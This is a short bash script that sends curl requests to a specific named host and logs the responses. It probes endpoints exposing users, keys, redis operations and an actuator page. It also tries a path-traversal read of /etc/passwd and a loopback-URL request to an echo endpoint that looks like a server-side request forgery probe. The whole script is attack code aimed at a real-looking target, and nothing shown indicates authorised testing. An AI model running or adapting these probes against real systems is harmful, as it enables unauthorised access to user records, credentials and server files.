#!/bin/bash
o=out.txt; > $o
p(){ echo "== GET $1" >> $o; curl -sk --max-time 20 -D /tmp/h -o /tmp/o "$1" || true; grep -iE '^HTTP|^content-type|^location' /tmp/h >> $o; echo "BODY: $(head -c 400 /tmp/o | tr -d '\n')" >> $o; }
q(){ echo "== POST $1 ${2:-{}}" >> $o; curl -sk --max-time 20 -X POST -H 'Content-Type: application/json' -d "${2:-{\}}" -D /tmp/h -o /tmp/o "$1" || true; grep -iE '^HTTP|^content-type|^www-auth' /tmp/h >> $o; echo "BODY: $(head -c 400 /tmp/o | tr -d '\n')" >> $o; }
B=https://elastic.messangi.me/kingslanding
p $B/i1/operations/redis
p $B/i1/operations/messab2b/gcbank
p $B/i1/operations/raven/gcbank
p $B/v2/users
p $B/v2/users?filter=gcbank
p $B/v2/keys
p $B/v2/myself
p $B/page/1
p $B/page/actuator
p $B/page/..%2f..%2f..%2fetc%2fpasswd
q $B/i1/echo '{"a":1}'
q $B/i1/echo 'https://127.0.0.1:8080/'
cat $o
